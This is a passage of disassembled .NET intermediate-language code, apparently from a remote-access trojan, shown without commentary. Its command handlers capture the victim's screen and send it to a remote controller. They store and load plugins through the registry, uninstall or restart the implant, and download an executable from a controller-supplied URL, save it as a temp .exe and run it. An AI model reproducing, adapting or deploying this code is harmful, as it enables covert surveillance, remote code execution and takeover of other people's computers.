      IL_0748:  ldloc.0
      IL_0749:  ldc.i4.2
      IL_074a:  ldelem.ref
      IL_074b:  callvirt   instance int32 [mscorlib]System.String::get_Length()
      IL_0750:  ldc.i4.s   10
      IL_0752:  cgt
      IL_0754:  stloc.s    V_30
      IL_0756:  ldloc.s    V_30
      IL_0758:  brfalse.s  IL_07a9

      IL_075a:  newobj     instance void [mscorlib]System.IO.MemoryStream::.ctor()
      IL_075f:  stloc.s    stream3
      IL_0761:  ldloc.0
      IL_0762:  ldc.i4.0
      IL_0763:  ldelem.ref
      IL_0764:  ldsfld     string j.OK::Y
      IL_0769:  ldloc.0
      IL_076a:  ldc.i4.1
      IL_076b:  ldelem.ref
      IL_076c:  ldsfld     string j.OK::Y
      IL_0771:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string,
                                                                  string)
      IL_0776:  callvirt   instance int32 [mscorlib]System.String::get_Length()
      IL_077b:  stloc.s    num3
      IL_077d:  ldloc.s    stream3
      IL_077f:  ldarg.0
      IL_0780:  ldloc.s    num3
      IL_0782:  ldarg.0
      IL_0783:  ldlen
      IL_0784:  conv.i4
      IL_0785:  ldloc.s    num3
      IL_0787:  sub.ovf
      IL_0788:  callvirt   instance void [mscorlib]System.IO.MemoryStream::Write(uint8[],
                                                                                 int32,
                                                                                 int32)
      IL_078d:  nop
      IL_078e:  ldloc.s    stream3
      IL_0790:  callvirt   instance uint8[] [mscorlib]System.IO.MemoryStream::ToArray()
      IL_0795:  call       uint8[] j.OK::ZIP(uint8[])
      IL_079a:  stloc.s    buffer3
      IL_079c:  ldloc.0
      IL_079d:  ldc.i4.1
      IL_079e:  ldelem.ref
      IL_079f:  ldloc.s    buffer3
      IL_07a1:  ldc.i4.3
      IL_07a2:  call       bool j.OK::STV(string,
                                          object,
                                          valuetype [mscorlib]Microsoft.Win32.RegistryValueKind)
      IL_07a7:  pop
      IL_07a8:  nop
      IL_07a9:  nop
      IL_07aa:  ldc.i4.5
      IL_07ab:  newarr     [mscorlib]System.String
      IL_07b0:  dup
      IL_07b1:  ldc.i4.0
      IL_07b2:  ldstr      "pl"
      IL_07b7:  stelem.ref
      IL_07b8:  dup
      IL_07b9:  ldc.i4.1
      IL_07ba:  ldsfld     string j.OK::Y
      IL_07bf:  stelem.ref
      IL_07c0:  dup
      IL_07c1:  ldc.i4.2
      IL_07c2:  ldloc.0
      IL_07c3:  ldc.i4.1
      IL_07c4:  ldelem.ref
      IL_07c5:  stelem.ref
      IL_07c6:  dup
      IL_07c7:  ldc.i4.3
      IL_07c8:  ldsfld     string j.OK::Y
      IL_07cd:  stelem.ref
      IL_07ce:  dup
      IL_07cf:  ldc.i4.4
      IL_07d0:  ldc.i4.0
      IL_07d1:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(int32)
      IL_07d6:  stelem.ref
      IL_07d7:  call       string [mscorlib]System.String::Concat(string[])
      IL_07dc:  call       bool j.OK::Send(string)
      IL_07e1:  pop
      IL_07e2:  ldloc.s    buffer3
      IL_07e4:  ldstr      "A"
      IL_07e9:  call       object j.OK::Plugin(uint8[],
                                               string)
      IL_07ee:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_07f3:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_07f8:  stloc.s    'instance'
      IL_07fa:  ldc.i4.5
      IL_07fb:  newarr     [mscorlib]System.String
      IL_0800:  dup
      IL_0801:  ldc.i4.0
      IL_0802:  ldstr      "ret"
      IL_0807:  stelem.ref
      IL_0808:  dup
      IL_0809:  ldc.i4.1
      IL_080a:  ldsfld     string j.OK::Y
      IL_080f:  stelem.ref
      IL_0810:  dup
      IL_0811:  ldc.i4.2
      IL_0812:  ldloc.0
      IL_0813:  ldc.i4.1
      IL_0814:  ldelem.ref
      IL_0815:  stelem.ref
      IL_0816:  dup
      IL_0817:  ldc.i4.3
      IL_0818:  ldsfld     string j.OK::Y
      IL_081d:  stelem.ref
      IL_081e:  dup
      IL_081f:  ldc.i4.4
      IL_0820:  ldloc.s    'instance'
      IL_0822:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0827:  ldnull
      IL_0828:  ldstr      "GT"
      IL_082d:  ldc.i4.0
      IL_082e:  newarr     [mscorlib]System.Object
      IL_0833:  ldnull
      IL_0834:  ldnull
      IL_0835:  ldnull
      IL_0836:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateGet(object,
                                                                                                                        class [mscorlib]System.Type,
                                                                                                                        string,
                                                                                                                        object[],
                                                                                                                        string[],
                                                                                                                        class [mscorlib]System.Type[],
                                                                                                                        bool[])
      IL_083b:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0840:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(object)
      IL_0845:  stloc.s    V_33
      IL_0847:  ldloca.s   V_33
      IL_0849:  call       string j.OK::ENB(string&)
      IL_084e:  stelem.ref
      IL_084f:  call       string [mscorlib]System.String::Concat(string[])
      IL_0854:  call       bool j.OK::Send(string)
      IL_0859:  pop
      IL_085a:  nop
      IL_085b:  leave      IL_0f04

      IL_0860:  nop
      IL_0861:  call       class [System.Windows.Forms]System.Windows.Forms.Screen [System.Windows.Forms]System.Windows.Forms.Screen::get_PrimaryScreen()
      IL_0866:  callvirt   instance valuetype [System.Drawing]System.Drawing.Rectangle [System.Windows.Forms]System.Windows.Forms.Screen::get_Bounds()
      IL_086b:  stloc.s    bounds
      IL_086d:  call       class [System.Windows.Forms]System.Windows.Forms.Screen [System.Windows.Forms]System.Windows.Forms.Screen::get_PrimaryScreen()
      IL_0872:  callvirt   instance valuetype [System.Drawing]System.Drawing.Rectangle [System.Windows.Forms]System.Windows.Forms.Screen::get_Bounds()
      IL_0877:  stloc.s    V_42
      IL_0879:  ldloca.s   V_42
      IL_087b:  call       instance int32 [System.Drawing]System.Drawing.Rectangle::get_Width()
      IL_0880:  ldloca.s   bounds
      IL_0882:  call       instance int32 [System.Drawing]System.Drawing.Rectangle::get_Height()
      IL_0887:  ldc.i4     0x21005
      IL_088c:  newobj     instance void [System.Drawing]System.Drawing.Bitmap::.ctor(int32,
                                                                                      int32,
                                                                                      valuetype [System.Drawing]System.Drawing.Imaging.PixelFormat)
      IL_0891:  stloc.s    image
      IL_0893:  ldloc.s    image
      IL_0895:  call       class [System.Drawing]System.Drawing.Graphics [System.Drawing]System.Drawing.Graphics::FromImage(class [System.Drawing]System.Drawing.Image)
      IL_089a:  stloc.s    g
      IL_089c:  ldloc.s    image
      IL_089e:  callvirt   instance int32 [System.Drawing]System.Drawing.Image::get_Width()
      IL_08a3:  ldloc.s    image
      IL_08a5:  callvirt   instance int32 [System.Drawing]System.Drawing.Image::get_Height()
      IL_08aa:  newobj     instance void [System.Drawing]System.Drawing.Size::.ctor(int32,
                                                                                    int32)
      IL_08af:  stloc.s    blockRegionSize
      IL_08b1:  ldloc.s    g
      IL_08b3:  ldc.i4.0
      IL_08b4:  ldc.i4.0
      IL_08b5:  ldc.i4.0
      IL_08b6:  ldc.i4.0
      IL_08b7:  ldloc.s    blockRegionSize
      IL_08b9:  ldc.i4     0xcc0020
      IL_08be:  callvirt   instance void [System.Drawing]System.Drawing.Graphics::CopyFromScreen(int32,
                                                                                                 int32,
                                                                                                 int32,
                                                                                                 int32,
                                                                                                 valuetype [System.Drawing]System.Drawing.Size,
                                                                                                 valuetype [System.Drawing]System.Drawing.CopyPixelOperation)
      IL_08c3:  nop
      .try
      {
        IL_08c4:  nop
        IL_08c5:  ldc.i4.s   32
        IL_08c7:  ldc.i4.s   32
        IL_08c9:  newobj     instance void [System.Drawing]System.Drawing.Size::.ctor(int32,
                                                                                      int32)
        IL_08ce:  stloc.s    blockRegionSize
        IL_08d0:  call       valuetype [System.Drawing]System.Drawing.Point [System.Windows.Forms]System.Windows.Forms.Cursor::get_Position()
        IL_08d5:  ldloc.s    blockRegionSize
        IL_08d7:  newobj     instance void [System.Drawing]System.Drawing.Rectangle::.ctor(valuetype [System.Drawing]System.Drawing.Point,
                                                                                           valuetype [System.Drawing]System.Drawing.Size)
        IL_08dc:  stloc.s    bounds
        IL_08de:  call       class [System.Windows.Forms]System.Windows.Forms.Cursor [System.Windows.Forms]System.Windows.Forms.Cursors::get_Default()
        IL_08e3:  ldloc.s    g
        IL_08e5:  ldloc.s    bounds
        IL_08e7:  callvirt   instance void [System.Windows.Forms]System.Windows.Forms.Cursor::Draw(class [System.Drawing]System.Drawing.Graphics,
                                                                                                   valuetype [System.Drawing]System.Drawing.Rectangle)
        IL_08ec:  nop
        IL_08ed:  leave.s    IL_0911

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_08ef:  dup
        IL_08f0:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_08f5:  stloc.s    exception12
        IL_08f7:  nop
        IL_08f8:  ldloc.s    exception12
        IL_08fa:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_08ff:  nop
        IL_0900:  ldloc.s    exception12
        IL_0902:  stloc.s    exception4
        IL_0904:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0909:  nop
        IL_090a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_090f:  leave.s    IL_0911

      }  // end handler
      IL_0911:  nop
      IL_0912:  ldloc.s    g
      IL_0914:  callvirt   instance void [System.Drawing]System.Drawing.Graphics::Dispose()
      IL_0919:  nop
      IL_091a:  ldloc.0
      IL_091b:  ldc.i4.1
      IL_091c:  ldelem.ref
      IL_091d:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToInteger(string)
      IL_0922:  ldloc.0
      IL_0923:  ldc.i4.2
      IL_0924:  ldelem.ref
      IL_0925:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToInteger(string)
      IL_092a:  newobj     instance void [System.Drawing]System.Drawing.Bitmap::.ctor(int32,
                                                                                      int32)
      IL_092f:  stloc.s    bitmap2
      IL_0931:  ldloc.s    bitmap2
      IL_0933:  call       class [System.Drawing]System.Drawing.Graphics [System.Drawing]System.Drawing.Graphics::FromImage(class [System.Drawing]System.Drawing.Image)
      IL_0938:  stloc.s    g
      IL_093a:  ldloc.s    g
      IL_093c:  ldloc.s    image
      IL_093e:  ldc.i4.0
      IL_093f:  ldc.i4.0
      IL_0940:  ldloc.s    bitmap2
      IL_0942:  callvirt   instance int32 [System.Drawing]System.Drawing.Image::get_Width()
      IL_0947:  ldloc.s    bitmap2
      IL_0949:  callvirt   instance int32 [System.Drawing]System.Drawing.Image::get_Height()
      IL_094e:  callvirt   instance void [System.Drawing]System.Drawing.Graphics::DrawImage(class [System.Drawing]System.Drawing.Image,
                                                                                            int32,
                                                                                            int32,
                                                                                            int32,
                                                                                            int32)
      IL_0953:  nop
      IL_0954:  ldloc.s    g
      IL_0956:  callvirt   instance void [System.Drawing]System.Drawing.Graphics::Dispose()
      IL_095b:  nop
      IL_095c:  newobj     instance void [mscorlib]System.IO.MemoryStream::.ctor()
      IL_0961:  stloc.s    stream4
      IL_0963:  ldstr      "CAP"
      IL_0968:  ldsfld     string j.OK::Y
      IL_096d:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0972:  stloc.s    V_33
      IL_0974:  ldloca.s   V_33
      IL_0976:  call       uint8[] j.OK::SB(string&)
      IL_097b:  starg.s    b
      IL_097d:  ldloc.s    stream4
      IL_097f:  ldarg.0
      IL_0980:  ldc.i4.0
      IL_0981:  ldarg.0
      IL_0982:  ldlen
      IL_0983:  conv.i4
      IL_0984:  callvirt   instance void [mscorlib]System.IO.MemoryStream::Write(uint8[],
                                                                                 int32,
                                                                                 int32)
      IL_0989:  nop
      IL_098a:  newobj     instance void [mscorlib]System.IO.MemoryStream::.ctor()
      IL_098f:  stloc.s    stream5
      IL_0991:  ldloc.s    bitmap2
      IL_0993:  ldloc.s    stream5
      IL_0995:  call       class [System.Drawing]System.Drawing.Imaging.ImageFormat [System.Drawing]System.Drawing.Imaging.ImageFormat::get_Jpeg()
      IL_099a:  callvirt   instance void [System.Drawing]System.Drawing.Image::Save(class [mscorlib]System.IO.Stream,
                                                                                    class [System.Drawing]System.Drawing.Imaging.ImageFormat)
      IL_099f:  nop
      IL_09a0:  ldloc.s    stream5
      IL_09a2:  callvirt   instance uint8[] [mscorlib]System.IO.MemoryStream::ToArray()
      IL_09a7:  call       string j.OK::md5(uint8[])
      IL_09ac:  stloc.s    str2
      IL_09ae:  ldloc.s    str2
      IL_09b0:  ldsfld     string j.OK::lastcap
      IL_09b5:  ldc.i4.0
      IL_09b6:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_09bb:  ldc.i4.0
      IL_09bc:  cgt.un
      IL_09be:  stloc.s    V_45
      IL_09c0:  ldloc.s    V_45
      IL_09c2:  brfalse.s  IL_09e6

      IL_09c4:  ldloc.s    str2
      IL_09c6:  stsfld     string j.OK::lastcap
      IL_09cb:  ldloc.s    stream4
      IL_09cd:  ldloc.s    stream5
      IL_09cf:  callvirt   instance uint8[] [mscorlib]System.IO.MemoryStream::ToArray()
      IL_09d4:  ldc.i4.0
      IL_09d5:  ldloc.s    stream5
      IL_09d7:  callvirt   instance int64 [mscorlib]System.IO.MemoryStream::get_Length()
      IL_09dc:  conv.ovf.i4
      IL_09dd:  callvirt   instance void [mscorlib]System.IO.MemoryStream::Write(uint8[],
                                                                                 int32,
                                                                                 int32)
      IL_09e2:  nop
      IL_09e3:  nop
      IL_09e4:  br.s       IL_09f1

      IL_09e6:  nop
      IL_09e7:  ldloc.s    stream4
      IL_09e9:  ldc.i4.0
      IL_09ea:  callvirt   instance void [mscorlib]System.IO.MemoryStream::WriteByte(uint8)
      IL_09ef:  nop
      IL_09f0:  nop
      IL_09f1:  ldloc.s    stream4
      IL_09f3:  callvirt   instance uint8[] [mscorlib]System.IO.MemoryStream::ToArray()
      IL_09f8:  call       bool j.OK::Sendb(uint8[])
      IL_09fd:  pop
      IL_09fe:  ldloc.s    stream4
      IL_0a00:  callvirt   instance void [mscorlib]System.IO.Stream::Dispose()
      IL_0a05:  nop
      IL_0a06:  ldloc.s    stream5
      IL_0a08:  callvirt   instance void [mscorlib]System.IO.Stream::Dispose()
      IL_0a0d:  nop
      IL_0a0e:  ldloc.s    image
      IL_0a10:  callvirt   instance void [System.Drawing]System.Drawing.Image::Dispose()
      IL_0a15:  nop
      IL_0a16:  ldloc.s    bitmap2
      IL_0a18:  callvirt   instance void [System.Drawing]System.Drawing.Image::Dispose()
      IL_0a1d:  nop
      IL_0a1e:  leave      IL_0f04

      IL_0a23:  nop
      IL_0a24:  nop
      IL_0a25:  ldloc.0
      IL_0a26:  ldc.i4.1
      IL_0a27:  ldelem.ref
      IL_0a28:  stloc.s    V_46
      IL_0a2a:  ldloc.s    V_46
      IL_0a2c:  ldstr      "~"
      IL_0a31:  ldc.i4.0
      IL_0a32:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_0a37:  brfalse.s  IL_0a59

      IL_0a39:  ldloc.s    V_46
      IL_0a3b:  ldstr      "!"
      IL_0a40:  ldc.i4.0
      IL_0a41:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_0a46:  brfalse.s  IL_0a62

      IL_0a48:  ldloc.s    V_46
      IL_0a4a:  ldstr      "@"
      IL_0a4f:  ldc.i4.0
      IL_0a50:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_0a55:  brfalse.s  IL_0a72

      IL_0a57:  br.s       IL_0a92

      IL_0a59:  nop
      IL_0a5a:  call       void j.OK::UNS()
      IL_0a5f:  nop
      IL_0a60:  br.s       IL_0a92

      IL_0a62:  nop
      IL_0a63:  ldc.i4.0
      IL_0a64:  call       void j.OK::pr(int32)
      IL_0a69:  nop
      IL_0a6a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
      IL_0a6f:  nop
      IL_0a70:  br.s       IL_0a92

      IL_0a72:  nop
      IL_0a73:  ldc.i4.0
      IL_0a74:  call       void j.OK::pr(int32)
      IL_0a79:  nop
      IL_0a7a:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
      IL_0a7f:  callvirt   instance string [mscorlib]System.IO.FileSystemInfo::get_FullName()
      IL_0a84:  call       class [System]System.Diagnostics.Process [System]System.Diagnostics.Process::Start(string)
      IL_0a89:  pop
      IL_0a8a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
      IL_0a8f:  nop
      IL_0a90:  br.s       IL_0a92

      IL_0a92:  nop
      IL_0a93:  leave      IL_0f04

      IL_0a98:  nop
      IL_0a99:  ldloc.2
      IL_0a9a:  ldstr      "up"
      IL_0a9f:  ldc.i4.0
      IL_0aa0:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_0aa5:  ldc.i4.0
      IL_0aa6:  cgt.un
      IL_0aa8:  stloc.s    V_47
      IL_0aaa:  ldloc.s    V_47
      IL_0aac:  brfalse.s  IL_0ab3

      IL_0aae:  br         IL_0c73

      IL_0ab3:  nop
      IL_0ab4:  ldnull
      IL_0ab5:  stloc.s    bytes
      IL_0ab7:  ldloc.0
      IL_0ab8:  ldc.i4.1
      IL_0ab9:  ldelem.ref
      IL_0aba:  ldc.i4.0
      IL_0abb:  callvirt   instance char [mscorlib]System.String::get_Chars(int32)
      IL_0ac0:  ldc.i4.s   31
      IL_0ac2:  ceq
      IL_0ac4:  stloc.s    V_48
      IL_0ac6:  ldloc.s    V_48
      IL_0ac8:  brfalse    IL_0b57

      .try
      {
        IL_0acd:  nop
        IL_0ace:  newobj     instance void [mscorlib]System.IO.MemoryStream::.ctor()
        IL_0ad3:  stloc.s    stream6
        IL_0ad5:  ldloc.0
        IL_0ad6:  ldc.i4.0
        IL_0ad7:  ldelem.ref
        IL_0ad8:  ldsfld     string j.OK::Y
        IL_0add:  call       string [mscorlib]System.String::Concat(string,
                                                                    string)
        IL_0ae2:  callvirt   instance int32 [mscorlib]System.String::get_Length()
        IL_0ae7:  stloc.s    num4
        IL_0ae9:  ldloc.s    stream6
        IL_0aeb:  ldarg.0
        IL_0aec:  ldloc.s    num4
        IL_0aee:  ldarg.0
        IL_0aef:  ldlen
        IL_0af0:  conv.i4
        IL_0af1:  ldloc.s    num4
        IL_0af3:  sub.ovf
        IL_0af4:  callvirt   instance void [mscorlib]System.IO.MemoryStream::Write(uint8[],
                                                                                   int32,
                                                                                   int32)
        IL_0af9:  nop
        IL_0afa:  ldloc.s    stream6
        IL_0afc:  callvirt   instance uint8[] [mscorlib]System.IO.MemoryStream::ToArray()
        IL_0b01:  call       uint8[] j.OK::ZIP(uint8[])
        IL_0b06:  stloc.s    bytes
        IL_0b08:  leave      IL_0bb9

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_0b0d:  dup
        IL_0b0e:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0b13:  stloc.s    exception13
        IL_0b15:  nop
        IL_0b16:  ldloc.s    exception13
        IL_0b18:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0b1d:  nop
        IL_0b1e:  ldloc.s    exception13
        IL_0b20:  stloc.s    exception5
        IL_0b22:  ldstr      "MSG"
        IL_0b27:  ldsfld     string j.OK::Y
        IL_0b2c:  ldstr      "Update ERROR"
        IL_0b31:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string)
        IL_0b36:  call       bool j.OK::Send(string)
        IL_0b3b:  pop
        IL_0b3c:  ldstr      "bla"
        IL_0b41:  call       bool j.OK::Send(string)
        IL_0b46:  pop
        IL_0b47:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0b4c:  nop
        IL_0b4d:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0b52:  leave      IL_0f04

      }  // end handler
      IL_0b57:  nop
      IL_0b58:  newobj     instance void [System]System.Net.WebClient::.ctor()
      IL_0b5d:  stloc.s    client2
      .try
      {
        IL_0b5f:  nop
        IL_0b60:  ldloc.s    client2
        IL_0b62:  ldloc.0
        IL_0b63:  ldc.i4.1
        IL_0b64:  ldelem.ref
        IL_0b65:  callvirt   instance uint8[] [System]System.Net.WebClient::DownloadData(string)
        IL_0b6a:  stloc.s    bytes
        IL_0b6c:  leave.s    IL_0bb8

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_0b6e:  dup
        IL_0b6f:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0b74:  stloc.s    exception14
        IL_0b76:  nop
        IL_0b77:  ldloc.s    exception14
        IL_0b79:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0b7e:  nop
        IL_0b7f:  ldloc.s    exception14
        IL_0b81:  stloc.s    exception6
        IL_0b83:  ldstr      "MSG"
        IL_0b88:  ldsfld     string j.OK::Y
        IL_0b8d:  ldstr      "Update ERROR"
        IL_0b92:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string)
        IL_0b97:  call       bool j.OK::Send(string)
        IL_0b9c:  pop
        IL_0b9d:  ldstr      "bla"
        IL_0ba2:  call       bool j.OK::Send(string)
        IL_0ba7:  pop
        IL_0ba8:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0bad:  nop
        IL_0bae:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0bb3:  leave      IL_0f04

      }  // end handler
      IL_0bb8:  nop
      IL_0bb9:  nop
      IL_0bba:  ldstr      "bla"
      IL_0bbf:  call       bool j.OK::Send(string)
      IL_0bc4:  pop
      IL_0bc5:  call       string [mscorlib]System.IO.Path::GetTempFileName()
      IL_0bca:  ldstr      ".exe"
      IL_0bcf:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0bd4:  stloc.s    fileName
      .try
      {
        IL_0bd6:  nop
        IL_0bd7:  ldstr      "MSG"
        IL_0bdc:  ldsfld     string j.OK::Y
        IL_0be1:  ldstr      "Updating To "
        IL_0be6:  ldloc.s    fileName
        IL_0be8:  newobj     instance void [mscorlib]System.IO.FileInfo::.ctor(string)
        IL_0bed:  callvirt   instance string [mscorlib]System.IO.FileInfo::get_Name()
        IL_0bf2:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string,
                                                                    string)
        IL_0bf7:  call       bool j.OK::Send(string)
        IL_0bfc:  pop
        IL_0bfd:  ldc.i4     0x7d0
        IL_0c02:  call       void [mscorlib]System.Threading.Thread::Sleep(int32)
        IL_0c07:  nop
        IL_0c08:  ldloc.s    fileName
        IL_0c0a:  ldloc.s    bytes
        IL_0c0c:  call       void [mscorlib]System.IO.File::WriteAllBytes(string,
                                                                          uint8[])
        IL_0c11:  nop
        IL_0c12:  ldloc.s    fileName
        IL_0c14:  ldstr      ".."
        IL_0c19:  call       class [System]System.Diagnostics.Process [System]System.Diagnostics.Process::Start(string,
                                                                                                                string)
        IL_0c1e:  pop
        IL_0c1f:  leave.s    IL_0c67

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_0c21:  dup
        IL_0c22:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0c27:  stloc.s    exception15
        IL_0c29:  nop
        IL_0c2a:  ldloc.s    exception15
        IL_0c2c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0c31:  nop
        IL_0c32:  ldloc.s    exception15
        IL_0c34:  stloc.s    exception7
        IL_0c36:  ldstr      "MSG"
        IL_0c3b:  ldsfld     string j.OK::Y
        IL_0c40:  ldstr      "Update ERROR "
        IL_0c45:  ldloc.s    exception7
        IL_0c47:  callvirt   instance string [mscorlib]System.Exception::get_Message()
        IL_0c4c:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string,
                                                                    string)
        IL_0c51:  call       bool j.OK::Send(string)
        IL_0c56:  pop
        IL_0c57:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0c5c:  nop
        IL_0c5d:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0c62:  leave      IL_0f04

      }  // end handler
      IL_0c67:  nop
      IL_0c68:  call       void j.OK::UNS()
      IL_0c6d:  nop
      IL_0c6e:  leave      IL_0f04

      IL_0c73:  nop
      IL_0c74:  ldloc.2
      IL_0c75:  ldstr      "Ex"
      IL_0c7a:  ldc.i4.0
      IL_0c7b:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_0c80:  ldc.i4.0
      IL_0c81:  ceq
      IL_0c83:  stloc.s    V_57
      IL_0c85:  ldloc.s    V_57
      IL_0c87:  brfalse    IL_0d67

      IL_0c8c:  ldsfld     object j.OK::PLG
      IL_0c91:  ldnull
      IL_0c92:  ceq
      IL_0c94:  stloc.s    V_60
      IL_0c96:  ldloc.s    V_60
      IL_0c98:  brfalse.s  IL_0cfb

      IL_0c9a:  ldstr      "PLG"
      IL_0c9f:  call       bool j.OK::Send(string)
      IL_0ca4:  pop
      IL_0ca5:  ldc.i4.0
      IL_0ca6:  stloc.s    num5
      IL_0ca8:  br.s       IL_0cbc

      IL_0caa:  ldloc.s    num5
      IL_0cac:  ldc.i4.1
      IL_0cad:  add.ovf
      IL_0cae:  stloc.s    num5
      IL_0cb0:  ldc.i4     0x3e8
      IL_0cb5:  call       void [mscorlib]System.Threading.Thread::Sleep(int32)
      IL_0cba:  nop
      IL_0cbb:  nop
      IL_0cbc:  ldsfld     object j.OK::PLG
      IL_0cc1:  ldnull
      IL_0cc2:  cgt.un
      IL_0cc4:  ldloc.s    num5
      IL_0cc6:  ldc.i4.s   20
      IL_0cc8:  ceq
      IL_0cca:  or
      IL_0ccb:  ldsfld     bool j.OK::Cn
      IL_0cd0:  ldc.i4.0
      IL_0cd1:  ceq
      IL_0cd3:  or
      IL_0cd4:  ldc.i4.0
      IL_0cd5:  ceq
      IL_0cd7:  stloc.s    V_62
      IL_0cd9:  ldloc.s    V_62
      IL_0cdb:  brtrue.s   IL_0caa

      IL_0cdd:  ldsfld     object j.OK::PLG
      IL_0ce2:  ldnull
      IL_0ce3:  ceq
      IL_0ce5:  ldsfld     bool j.OK::Cn
      IL_0cea:  ldc.i4.0
      IL_0ceb:  ceq
      IL_0ced:  or
      IL_0cee:  stloc.s    V_63
      IL_0cf0:  ldloc.s    V_63
      IL_0cf2:  brfalse.s  IL_0cf9

      IL_0cf4:  leave      IL_0f04

      IL_0cf9:  nop
      IL_0cfa:  nop
      IL_0cfb:  nop
      IL_0cfc:  ldc.i4.1
      IL_0cfd:  newarr     [mscorlib]System.Object
      IL_0d02:  dup
      IL_0d03:  ldc.i4.0
      IL_0d04:  ldarg.0
      IL_0d05:  stelem.ref
      IL_0d06:  stloc.s    arguments
      IL_0d08:  ldc.i4.1
      IL_0d09:  newarr     [mscorlib]System.Boolean
      IL_0d0e:  dup
      IL_0d0f:  ldc.i4.0
      IL_0d10:  ldc.i4.1
      IL_0d11:  stelem.i1
      IL_0d12:  stloc.s    copyBack
      IL_0d14:  ldsfld     object j.OK::PLG
      IL_0d19:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0d1e:  ldnull
      IL_0d1f:  ldstr      "ind"
      IL_0d24:  ldloc.s    arguments
      IL_0d26:  ldnull
      IL_0d27:  ldnull
      IL_0d28:  ldloc.s    copyBack
      IL_0d2a:  ldc.i4.1
      IL_0d2b:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateCall(object,
                                                                                                                         class [mscorlib]System.Type,
                                                                                                                         string,
                                                                                                                         object[],
                                                                                                                         string[],
                                                                                                                         class [mscorlib]System.Type[],
                                                                                                                         bool[],
                                                                                                                         bool)
      IL_0d30:  pop
      IL_0d31:  ldloc.s    copyBack
      IL_0d33:  ldc.i4.0
      IL_0d34:  ldelem.u1
      IL_0d35:  stloc.s    V_64
      IL_0d37:  ldloc.s    V_64
      IL_0d39:  brfalse.s  IL_0d60

      IL_0d3b:  ldloc.s    arguments
